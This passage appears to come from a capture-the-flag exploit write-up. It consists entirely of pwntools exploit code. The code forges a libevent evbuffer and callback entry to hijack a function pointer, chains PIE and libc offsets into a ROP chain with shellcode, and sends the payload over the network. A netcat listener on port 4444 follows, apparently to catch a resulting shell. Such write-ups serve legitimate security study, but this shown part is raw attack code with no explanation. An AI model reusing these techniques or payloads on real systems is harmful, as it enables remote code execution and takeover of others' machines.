    0x08: p64(0),                   # last = NULL
    0x10: p64(fake_output),         # last_with_datap = self
    0x18: p64(0),                   # total_len
    0x20: p64(0),                   # n_add_for_cb
    0x28: p64(0),                   # n_del_for_cb
    0x30: p64(0),                   # lock = NULL
    0x38: p64(0),                   # flags + padding，别开 deferred
    0x40: p64(0),                   # deferred_cb_queue = NULL
    0x48: p32(1) + p32(0),          # refcnt = 1
    0x50: b'\x00' * 0x28,           # fake_deferred_cb，先全 0
    0x78: p64(fake_cb),             # callbacks = &fake_cb
    0x80: p64(0),                   # parent = NULL

    # fake evbuffer_cb_entry
    0x88: p64(0),                   # next = NULL
    0x90: p64(fake_output + 0x78),  # prev_nextp
    0x98: p64(target),              # cb_func
    0xA0: p64(cb_arg),              # cbarg
    0xA8: p64(pie+0x13A3),    # flags
    0xE0: p64(pie+0x40c8+0x500)
}, filler=b'\x00')
obj+=p64(pie+0x13A3)*0x10
obj+=rop+p64(Libc+0x2b78e)
obj+=shellcode
payload=p64(pie+0x40c8)+obj   #0x5555555580c0  === offset + 0x40c0
payload=p64(pie+0x4040+0x80)+p64(1)*3+p64(pie+0x4040+0x80-0x118)+p64(0)*3+payload
pause()
io, pkt = tcp_query(build_payload("1.1.1.1",payload))
```

---

```
$ nc -lnvp 4444
```
